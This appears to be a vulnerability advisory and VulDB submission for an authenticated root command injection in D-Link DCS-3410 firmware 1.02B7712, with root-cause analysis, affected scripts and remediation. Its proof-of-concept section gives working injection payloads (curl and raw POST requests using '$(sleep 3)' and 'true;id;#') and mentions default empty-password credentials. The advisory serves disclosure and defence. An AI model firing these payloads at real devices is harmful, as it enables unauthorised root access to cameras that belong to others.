# [CVE-TBD] D-Link DCS-3410 1.02B7712 Authenticated OS Command Injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-3410
- Version or Commit: 1.02B7712 (Rev.A, update image `dcs3410_firmware_1027712.bin`, SHA-256 `97b80030f71b5e62ea0129ea6480baba54ff038d108910a76add2104dec5c0d9`)
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DCS-3410 firmware 1.02B7712. The web interface implements most configuration handlers as POSIX shell scripts that share a request parser, /var/www/cgiMain.sh and /var/www/infMain.sh, which turns the GET query string and the application/x-www-form-urlencoded POST body into shell assignments with eval $(urlDecode ...). The helper /bin/urlDecode emits key="value" and escapes only the double quote and the backslash, so $, backticks and ${} survive inside the double quotes and the shell performs command substitution when eval re-parses the text; when the request contains no '=' character the helper instead echoes the input completely unquoted and appends ="", so arbitrary shell syntax such as ';' is evaluated once the trailing fragment is commented out with '#'. 33 CGI scripts source this framework; /users/verify.cgi and /cgi/logout.cgi require only a valid account, so a low-privileged Users-role login (for example the account "viewer") reaches the sink, and lighttpd as well as every CGI process runs as root. Reproduction: GET /users/verify.cgi?a=%24(sleep%203) delays the response from 0.4 s to 3.4 s with any valid credential, and GET /users/verify.cgi?true%3Bid%3B%23 returns "uid=0 gid=0" in the response body, proving root command execution from a non-administrator session. The same defective framework is known from other D-Link cameras that share the Alpha Networks OEM web interface, and the defect is still present in this 1.02B7712 security-patch build. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

D-Link DCS-3410 firmware 1.02B7712 exposes an authenticated OS command
injection. Most configuration handlers are POSIX shell scripts that share a
small request-parsing framework. That framework converts the raw query string or
POST body into shell assignments by running `eval $(urlDecode ...)`. The helper
`/bin/urlDecode` produces `name="value"` and escapes only `"` and `\`, so `$`,
backticks and `${}` remain active inside the double quotes and the shell performs
command substitution while `eval` parses the assignment. A second weakness in the
same helper prints the request completely unquoted when it contains no `=`,
allowing arbitrary shell syntax. lighttpd and every CGI execute as root, so any
account that can log in to the web interface — including the low-privileged
Users role — obtains root command execution.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link (device OEM: Alpha Networks) |
| Product | DCS-3410 (PoE Internet Camera), hardware revision A |
| Tested firmware | 1.02B7712 (internal version `1.0.0-7712`, build 7712) |
| Update image | `dcs3410_firmware_1027712.bin`, 6,978,083 bytes |
| Image SHA-256 | `97b80030f71b5e62ea0129ea6480baba54ff038d108910a76add2104dec5c0d9` |
| Download SHA-256 | `77fe06ec7957a29b16967bccbd716ecba8d23080b7418d2ae2c5c2d55c91414a` (`DCS-3410_FIRMWARE_1.02B7712.ZIP`) |
| CPU / ABI | ARM 32-bit little endian, Linux, uClibc 0.9.28, busybox 1.01 |
| Web server | `/sbin/lighttpd` 1.4.19, `server.tag = dcs-lig-httpd` |
| Filesystem | CramFS root filesystem at image offset 1,071,651 (5,431,296 bytes, 1023 files) |
| Vulnerable scripts | `/var/www/cgiMain.sh` (680 B, sha256 `60ff4f418758c8fdb7e8281459692805c4d84efaabed69fb1068ae6698169b7b`), `/var/www/infMain.sh` (2,972 B, sha256 `069364b4292a2eea34b4e9fef46f8cefd3873365ee6f754b2f37e5d25c4eca49`) |
| Vulnerable helper | `/bin/urlDecode` (4,696 B, sha256 `6c777028c90fbfb154dd660be6e5941af8e664d2c2b771f5cb2f42c9deeea4b1`) |

### Vulnerability Details and Root Cause

`/var/www/cgiMain.sh` (`doIt()`) and `/var/www/infMain.sh` (`doIt()`) contain the
same parser:

```sh
if [ "$REQUEST_METHOD" = "POST" ]; then
    if [ "$CONTENT_TYPE" = "application/x-www-form-urlencoded" ]; then
        read PARAMETERS
        if [ "$PARAMETERS" != "" ]; then
            eval $(urlDecode "$PARAMETERS") || exit 1
            __dirty="true"
        fi
    else
        eval $(formData "$CONTENT_TYPE") || exit 1
        __dirty="true"
    fi
elif [ "$REQUEST_METHOD" = "GET" ]; then
    if [ "$QUERY_STRING" != "" ]; then
        eval $(urlDecode "$QUERY_STRING") || exit 1
        __dirty="true"
    fi
fi
```

`eval` is applied to the standard output of `urlDecode`, i.e. to text the
attacker controls. `urlDecode` output encoding was measured on the device:

| request text | `urlDecode` output |
| --- | --- |
| `a=1;id>/tmp/x;` | `a="1;id>/tmp/x;"` |
| `a=x";id;\#` | `a="x\";id;\\#"` |
| `a=$(id)` | `a="$(id)"` |
| `true;cp /etc/hostname /tmp/x;#` | `true;cp /etc/hostname /tmp/x;#=""` |
| `; $(id)` | `; $(id)=""` |

Two defects follow from the same output routine:

1. **Command substitution survives inside the quotes.** Only `"` (0x22) and `\`
   (0x5C) are backslash-prefixed. Because the value is emitted inside double
   quotes, `$`, backticks and `${}` still expand: `a="$(sleep 3)"` runs `sleep 3`
   while `eval` parses the assignment.
2. **No quoting at all when the request has no `=`.** The helper then echoes the
   input verbatim and appends `=""`. That trailing token is a statement fragment,
   so any shell syntax in the input is evaluated. Appending `#` comments the
   fragment out: `?true%3Bid%3B%23` becomes `eval 'true;id;#=""'`.

Neither defect remediates the other: escaping `$` does not neutralise `;`, and
quoting the no-`=` branch does not neutralise `$()` inside quoted values.

### Vulnerable Component / Function / Call Chain

```
lighttpd (uid 0)
  -> mod_cgi execve /var/www/<handler>.cgi
     -> . ../cgiMain.sh  (or ../infMain.sh)
        -> doIt()
           -> urlDecode "$QUERY_STRING"   (/bin/urlDecode)
           -> eval <urlDecode output>     (/bin/sh, uid 0)
              -> attacker command executes as root
```

33 CGI scripts source this framework:

* Any valid account: `/users/verify.cgi`, `/cgi/logout.cgi`
* Administrator: `/cgi/admin/{export_log,logout,pib,rs485,st_log,support_adv,support_home,support_men,support_status,support_tools,telnetd,tools_default,tools_firmware,update}.cgi`
  (`factoryUpdate.cgi` and `forceUpdate.cgi` are symlinks to `update.cgi`), and
  `/config/{audio,camera_info,datetime,ddns,ddnsproviders,firmwareupgrade,httpport,led,pppoe,system_reboot,system_reset,upnp,user_del,user_list,user_mod}.cgi`

### Authentication Requirements and Attack Conditions

* The attacker needs one valid web-interface account (`GET /users/verify.cgi`
  is protected by lighttpd `auth.require` with `valid-user`).
* No administrator rights are required. The Users role is intended only for
  viewing video; it is enough to reach the sink.
* Default credentials are `admin` with an empty password on this firmware
  family, so the prerequisite is often met without any guessing.
* The device must be reachable over HTTP (default port 80).

### Proof of Concept and Reproduction

Raw requests are in `poc-request.txt`; `poc.sh` automates the timing proof.

```
# 1) baseline
curl -s -o /dev/null -w '%{time_total}\n' -u <user>:<pass> \
     'http://<device>/users/verify.cgi?a=1'

# 2) command substitution executes (expect ~3 s instead of ~0.4 s)
curl -s -o /dev/null -w '%{time_total}\n' -u <user>:<pass> \
     'http://<device>/users/verify.cgi?a=%24(sleep%203)'

# 3) root command execution, output reflected in the response
curl -s -u <user>:<pass> 'http://<device>/users/verify.cgi?true%3Bid%3B%23'
# -> uid=0 gid=0
```

POST form bodies (same parser) also work:

```
POST /users/verify.cgi HTTP/1.1
Host: <device>
Authorization: Basic <base64 of user:pass>
Content-Type: application/x-www-form-urlencoded
Content-Length: 27

true;echo PWNED_BY_DCS3410;#
```

The injection is proven by response timing and by the command's output appearing
in the HTTP response.

### Observed Results and Evidence

Timing, three repetitions each, on rehosted vendor firmware:

| request | run 1 | run 2 | run 3 |
| --- | --- | --- | --- |
| `a=1` | 0.392 s | 0.414 s | 0.404 s |
| `a=$(sleep 3)` | 3.423 s | 3.420 s | 3.423 s |

Root execution, low-privileged account:

```
GET /users/verify.cgi?true%3Bid%3B%23
HTTP/1.1 200 OK
Transfer-Encoding: chunked
Server: dcs-lig-httpd

uid=0 gid=0
```

Privilege boundary confirmed on the same session:

```
GET /cgi/admin/tools_system.cgi   (low-privileged account)  -> 401
GET /cgi/admin/tools_system.cgi   (administrator)           -> 200
GET /users/verify.cgi             (low-privileged account)  -> 200
```

A file-write variant (`true;cp /etc/hostname /tmp/proof;#`) created a file
containing the device hostname, confirming write access to the firmware
filesystem. Requests were served by the vendor's own ARM CGI binaries and
lighttpd; `/cgi/index.cgi` returns the genuine firmware XML
(`<version>1.02_patch02</version><build>7712</build>`), which confirms the
request path reaches real firmware code.

### Security Impact

Remote command execution as root over HTTP. Consequences on a camera include:

* reading and modifying the configuration database and the product information
  block (administrator and user password digests, MAC address, network config);
* replacing or corrupting firmware, and disabling/altering recording;
* using the device as a pivot into the camera VLAN;
* persistent compromise and loss of confidentiality of the video stream.

The confidentiality, integrity and availability impact is total for the device,
and the attack requires only a viewer-level login.

### CWE and CVSS Vector

* CWE-78: Improper Neutralization of Special Elements used in an OS Command
  ('OS Command Injection')
* `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` — 8.8 (High)

The score reflects verified root code execution from a low-privileged
authenticated session.

### Related CVEs / Novelty Analysis

* **CVE-2013-1599** (CORE-2013-0303) reports command injection in
  `/var/www/cgi-bin/rtpd.cgi`, where `eval "$(echo $QUERY_STRING | sed -e 's/&/ /g')"`
  was used. That file and directory do not exist in 1.02B7712; the component
  reported here (`cgiMain.sh` / `infMain.sh` / `urlDecode`) is a different code
  path with a different fix. Firmware 1.02B7712 is D-Link's security-patch build
  for CORE-2013-0303, so the specific script named in that advisory was removed
  while the shared framework defect remained.
* **CVE-2013-1600 / 1601 / 1602 / 1603** concern the UPnP stream, `lums.cgi`,
  RTSP session cookies and the RTSP hard-coded password. The `upnp` directory and
  `lums.cgi` are absent from this build, and the RTSP backdoor constant `:?*` is
  no longer present in `/sbin/rtspd`.
* The same framework defect has been reported for other D-Link cameras that use
  the same Alpha Networks OEM web interface, on different models and firmware
  versions. This entry documents the DCS-3410, whose 1.02B7712 firmware is not
  covered by any public CVE for this component, and additionally documents the
  no-`=` injection branch, which escaping `$` alone would not fix.

### Suggested Remediation

1. Stop evaluating request data as shell source. Parse `QUERY_STRING` /
   `CONTENT_TYPE` bodies in C (or in a CGI library) and pass values to handlers as
   data, not as code.
2. If `eval` must be retained short-term, make `urlDecode` emit shell-safe output:
   single-quote every value with `'\''` escaping, reject keys/values containing
   anything outside an allow-list, and emit nothing at all for input without an
   `=`.
3. Never run the web server or CGI handlers as root; the camera should run
   lighttpd as an unprivileged user with only the specific device nodes it needs.
4. Apply the fix at the framework level (`cgiMain.sh`, `infMain.sh`,
   `urlDecode`) so every one of the 33 handlers is covered, rather than patching
   individual scripts.

### Disclosure Status

* Reported to the vendor: yes (vendor notification handled by the team).
* CVE request: pending (this document uses `[CVE-TBD]`).
* Public disclosure: after CVE assignment.
